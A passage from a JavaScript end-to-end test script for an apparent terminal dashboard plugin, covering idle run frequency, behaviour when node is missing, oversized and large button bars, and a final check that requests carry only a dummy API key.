            `and gives the mod, through $.session.usage(), ${JSON.stringify(modPayload.context_window)}`,
        )
      }
      const missing = Object.keys(linePayload).filter(key => !(key in modPayload))
      t.finding(
        5,
        `the mod's payload lacks fields the status line's has: ${missing.join(', ')}; so marks differ` +
          (status.some(line => line.text.includes('💭')) && !band.some(line => line.text.includes('💭')) ? ' (the status line draws 💭 for thinking, the band does not)' : ''),
      )
    },
  )
}

// ---------------------------------------------------------------------------
// J: cost while idle, and noise
// ---------------------------------------------------------------------------

/** Every finished run of the engine or the handler, from the debug log: when, exit code, how long, how much it printed. */
function processRuns(session) {
  const runs = []
  const pattern = new RegExp(`^(\\S+) \\[\\w+\\] \\$\\.process\\.run \\(${MOD}\\): node exited (\\d+) in (\\d+)ms, (\\d+) \\+`)
  for (const line of session.debugText().split(/\r?\n/)) {
    const match = pattern.exec(line)
    if (match) runs.push({ at: Date.parse(match[1]), exit: Number(match[2]), ms: Number(match[3]), chars: Number(match[4]) })
  }
  return runs
}

/** The folders the mod's programs were started in, from the debug log. */
function processFolders(session) {
  const folders = []
  const pattern = new RegExp(`\\$\\.process\\.run \\(${MOD}\\): (\\S+) with (\\d+) args in (.+) \\(pid \\d+\\)`)
  for (const line of session.debugText().split(/\r?\n/)) {
    const match = pattern.exec(line)
    if (match) folders.push(match[3])
  }
  return folders
}

async function scenarioJ() {
  await scenario('J', 'cost while idle (150 s), and the pace after a click', { pluginDir: PLUGIN, ...WIDE, fullscreen: true }, async (ctx, t) => {
    const { session } = ctx
    await session.waitForPrompt(30000)
    await session.waitFor(MEDAL, 15000)
    const began = Date.now()
    await sleep(150000)
    const ended = Date.now()
    const within = (from, to) => processRuns(session).filter(run => run.at >= from && run.at < to)
    const all = within(began, ended)
    const gaps = all.slice(1).map((run, i) => Math.round((run.at - all[i].at) / 1000))
    await t.step(1, 'idle for 150 s: the engine runs every 5 s for the first minute, then about every 30 s', async () => {
      const first = within(began, began + 60000)
      const later = within(began + 60000, ended)
      assert(first.length >= 9 && first.length <= 13, `${first.length} runs in the first 60 s`)
      assert(later.length >= 2 && later.length <= 4, `${later.length} runs in the next 90 s`)
      assert(all.every(run => run.exit === 0), 'a run failed')
      const average = all.reduce((sum, run) => sum + run.ms, 0) / all.length
      return (
        `${first.length} runs of \`node statusline.js --layout\` in the first 60 s, ${later.length} in the next 90 s, nobody typing; ` +
        `seconds between runs: ${gaps.join(' ')}; ${average.toFixed(0)} ms each on average (longest ${Math.max(...all.map(run => run.ms))} ms), every one exit 0`
      )
    })
    await t.step(2, 'a click brings the 5 s pace back', async () => {
      const name = bar.sessionName(session)
      const pressed = bar.presses(session).length
      const clicked = Date.now()
      await session.click(name.col + 1, name.row)
      await bar.waitPress(session, 'session:0', pressed, 8000)
      await sleep(22000)
      const after = within(clicked, Date.now())
      const paced = after.slice(1).map((run, i) => Math.round((run.at - after[i].at) / 1000))
      assert(after.length >= 3 && after.length <= 6, `${after.length} runs in the 22 s after the click`)
      return `a click on the session name (a copy), then ${after.length} runs in 22 s; seconds between them: ${paced.join(' ')}`
    })
    const perHour = Math.round(12 + ((3600 - 60) / 30))
    t.info('2b', `an idle session therefore starts about ${perHour} node processes in its first hour without a press or a turn (it was about 720 with a run every 5 s)`)
  })
}

// ---------------------------------------------------------------------------
// K: no bar to draw, and bars at the limits
// ---------------------------------------------------------------------------

/** The band's rows when it holds no medal: the block of rows right above the prompt box. */
function bandBlock(session) {
  const box = session.promptBox()
  const lines = session.screen()
  const rows = []
  if (box === null) return rows
  let row = box.row - 2
  while (row >= 1 && (lines[row - 1].trim() === '' || /^\s{8,}/.test(lines[row - 1]))) row -= 1
  for (; row >= 1 && lines[row - 1].trim() !== '' && !/^\s{8,}/.test(lines[row - 1]); row -= 1) {
    rows.unshift({ row, text: lines[row - 1].replace(/\[-\]\s*$/, '').trimEnd() })
  }
  return rows
}

const modNotices = session =>
  session
    .debugText()
    .split(/\r?\n/)
    .filter(line => line.includes(`[${MOD}] $.ui.log`))
    .map(line => line.slice(line.indexOf('$.ui.log')))

async function scenarioKN() {
  const program = findClaude()
  if (/\.(cmd|bat)$/i.test(program)) {
    process.stdout.write('\n--- K: no `node` on the child\'s PATH\n')
    report('NOT RUN', 'K1', `claude is ${program}, a script that itself needs node: a PATH without node would not start it`)
    return
  }
  const hasNode = dir => ['node', 'node.exe'].some(name => fs.existsSync(path.join(dir, name)))
  await scenario(
    'K',
    'the engine cannot start: no `node` on the child\'s PATH',
    {
      pluginDir: PLUGIN,
      ...WIDE,
      fullscreen: true,
      env: dirs => ({ PATH: [dirs.bin, ...parentPathEntries().filter(dir => !hasNode(dir))].join(path.delimiter) }),
    },
    async (ctx, t) => {
      const { session } = ctx
      await t.step(1, 'with no node to start, the band is one dim line that says so', async () => {
        await session.waitForPrompt(30000)
        await session.waitFor('dashboard:', 15000)
        const rows = bandBlock(session)
        assert(rows.length === 1, `the band has ${rows.length} rows: ${rows.map(row => row.text).join(' / ')}`)
        assert(rows[0].text === 'dashboard: could not start node', `the line is ${quote(rows[0].text)}`)
        const style = session.styleOf('dashboard:')
        return `screen row ${rows[0].row}: ${quote(rows[0].text)}, drawn ${style.dim ? 'dim' : `in the grey the theme gives dim text (${style.fg})`}; debug log: ${quote(modNotices(session).pop() || '')}`
      })
      await t.step(2, 'the session stays usable: a prompt gets its reply', async () => {
        const began = Date.now()
        const request = await turn(ctx, 'hi')
        return `reply to turn ${request.mainTurn} on screen ${Date.now() - began} ms after typing began; the line is still ${quote(bandBlock(session)[0].text)}`
      })
    },
  )
}

async function scenarioKX() {
  // Valid for the engine's own checks, and 48 MB if every part were written out.
  const action = `https://example.com/${'a'.repeat(8000 - 'https://example.com/'.length)}`
  await scenario(
    'K',
    'a bar too large to draw: 6 rows, each one widget of 1000 one-cell atoms sharing one 8000-character address',
    {
      pluginDir: PLUGIN,
      ...WIDE,
      fullscreen: true,
      prepare: dirs =>
        writeBar(dirs, manifest => {
          manifest.rows = [0, 1, 2, 3, 4, 5].map(row => ({
            budget: 1000,
            items: [{ id: `big${row}`, action, atoms: Array.from({ length: 1000 }, () => ({ label: 'x', width: 1 })) }],
          }))
        }),
    },
    async (ctx, t) => {
      const { session } = ctx
      await t.step(3, 'the engine itself answers `--layout` with "bar too large" (past 1,000,000 characters)', async () => {
        await session.waitForPrompt(30000)
        const began = Date.now()
        const run = spawnSync(process.execPath, [path.join(session.pluginDirs[0], 'statusline', 'statusline.js'), '--layout'], {
          input: '{}',
          encoding: 'utf8',
          env: { ...session.env, CLAUDECTL_PLATFORM: '' },
          cwd: session.pluginDirs[0],
          timeout: 30000,
          maxBuffer: 64 * 1024 * 1024,
        })
        assert(run.status === 0, `exit ${run.status}`)
        assert(run.stdout.trim() === '{"v":1,"error":"bar too large"}', `the engine printed ${run.stdout.slice(0, 120)}`)
        const manifest = fs.statSync(path.join(session.dirs.home, '.claude', 'dashboard.json')).size
        return `for a dashboard.json of ${manifest} bytes: ${run.stdout.trim()} (${run.stdout.trim().length} characters, exit 0, ${Date.now() - began} ms)`
      })
      await t.step(4, 'the band says the bar is too large, in one dim line', async () => {
        await session.waitFor('dashboard:', 15000)
        const rows = bandBlock(session)
        assert(rows.length === 1 && rows[0].text === 'dashboard: the bar is too large to draw', `the band is ${quote(rows.map(row => row.text).join(' / '))}`)
        return `screen row ${rows[0].row}: ${quote(rows[0].text)}; debug log: ${quote(modNotices(session).pop() || '')}`
      })
      await t.step(5, 'the session stays responsive: a prompt gets its reply', async () => {
        const began = Date.now()
        const request = await turn(ctx, 'hi')
        const runs = processRuns(session)
        return `reply to turn ${request.mainTurn} on screen ${Date.now() - began} ms after typing began; engine runs so far: ${runs.length}, ${Math.max(...runs.map(run => run.ms))} ms the longest`
      })
    },
  )
}

async function scenarioKL() {
  await scenario(
    'K',
    'a large valid bar: 6 rows of 50 one-glyph Buttons',
    {
      pluginDir: PLUGIN,
      ...WIDE,
      fullscreen: true,
      prepare: dirs =>
        writeBar(dirs, manifest => {
          manifest.rows = [0, 1, 2, 3, 4, 5].map(row => {
            const items = []
            for (let i = 0; i < 50; i++) {
              if (i > 0) items.push({ sep: 'space' })
              items.push({ id: `b${row * 50 + i}`, action: 'claudectl://compact/', atoms: [{ label: 'x', width: 1 }] })
            }
            return { budget: 150, items }
          })
        }),
    },
    async (ctx, t) => {
      const { server, session } = ctx
      const marks = () => bandBlock(session).filter(row => !/^compact: /.test(row.text))
      await t.step(6, '300 one-glyph Buttons are drawn whole, and the engine refuses no tree', async () => {
        await session.waitForPrompt(30000)
        await session.waitUntil(() => marks().reduce((sum, row) => sum + row.text.split(/\s+/).filter(token => token === 'x').length, 0) === 300, 15000, '300 marks in the band')
        const rows = marks()
        const refused = session.debugText().split(/\r?\n/).filter(line => /returned a tree|refuses|hook skipped|wrong shape/i.test(line) && line.includes(MOD))
        assert(refused.length === 0, `debug log: ${refused[0]}`)
        const renders = []
        for (const line of session.debugText().split(/\r?\n/)) {
          const match = new RegExp(`hooks module ${MOD}@inline ui\\.render settled in ([\\d.]+)ms`).exec(line)
          if (match) renders.push(Number(match[1]))
        }
        const runs = processRuns(session)
        return (
          `${rows.length} rows of 50 (screen rows ${rows[0].row}-${rows[rows.length - 1].row}, prompt box on row ${session.promptBox().row}); ` +
          `no "returned a tree AbovePrompt refuses" line; the hook drew it in at most ${Math.max(...renders).toFixed(0)} ms; the engine's answer is ${runs[runs.length - 1].chars} characters in ${runs[runs.length - 1].ms} ms`
        )
      })
      await t.step(7, 'one of the 300 is pressed with a click, the ring walks them with tab, and a prompt still gets its reply', async () => {
        const rows = marks()
        const hits = session.findAll('x', { row: rows[2].row })
        const target = hits[20]
        const pressed = bar.presses(session).length
        await session.click(target.col, target.row)
        await session.waitFor('compact: [ compact now ] [ × ]', 8000)
        const press = await bar.waitPress(session, 'b120:0', pressed, 8000)
        const close = session.find('[ × ]')
        await session.click(close.col + 2, close.row)
        await session.waitForGone('compact: [', 8000)
        await session.key('esc')
        await session.keys('ctrl+x', 'tab', 'tab', 'tab')
        await sleep(200)
        const ring = session.highlighted({ row: rows[0].row })[0]
        await session.key('esc')
        const began = Date.now()
        const request = await turn(ctx, 'hi')
        assert(server.compactions().length === 0, 'a compaction request was sent')
        return (
          `click on the 21st mark of row 3 (engine: ui.press ${press.key}) opened the compact row, × closed it, nothing sent; ` +
          `ctrl+x tab then 2 × tab put the ring on column ${ring ? ring.col : '?'} of row 1; reply to turn ${request.mainTurn} on screen ${Date.now() - began} ms after typing began`
        )
      })
    },
  )
}

// After everything: what all the scenarios' debug logs and request logs held.
async function summary() {
  process.stdout.write('\n--- across every scenario of this run\n')
  const distinct = [...new Set(noise.map(line => line.replace(/\d+(\.\d+)?/g, '#')))]
  if (distinct.length === 0) {
    report('PASS', 'J3', `no debug log of ${scenariosSeen} sessions names a skipped hook, an over-budget hook or a refused tree of this mod`)
  } else {
    report('FINDING', 'J3', `the debug logs of ${scenariosSeen} sessions hold ${noise.length} lines about this mod being skipped, over budget or refused; ${distinct.length} distinct:`)
    for (const line of distinct.slice(0, 8)) report('FINDING', 'J3', `  ${line}`)
  }
  if (badAuth.length === 0) {
    report('PASS', 'J4', 'every model request of every session carried the harness\'s dummy key in x-api-key; none carried a bearer token')
  } else {
    report('FAIL', 'J4', `requests with other credentials: ${badAuth.join(', ')}`)
  }
}

const GROUPS = {
  FA: scenarioFA,
  FD: scenarioFD,
  FM: scenarioFM,
  FE: scenarioFE,
  FS: scenarioFS,
  FH: scenarioFH,
  G: scenarioG,
  H: scenarioH,
  I: scenarioI,
  J: scenarioJ,
  KN: scenarioKN,
  KX: scenarioKX,
  KL: scenarioKL,
}
// `F` and `K` name their scenarios together.
const TOGETHER = { F: ['FA', 'FD', 'FM', 'FE', 'FS', 'FH'], K: ['KN', 'KX', 'KL'] }
const wanted = process.argv.slice(2).map(name => name.toUpperCase())
process.argv.splice(2, process.argv.length, ...wanted.flatMap(name => TOGETHER[name] || [name]))

main(GROUPS, { limitMs: 20 * 60 * 1000, atEnd: summary })
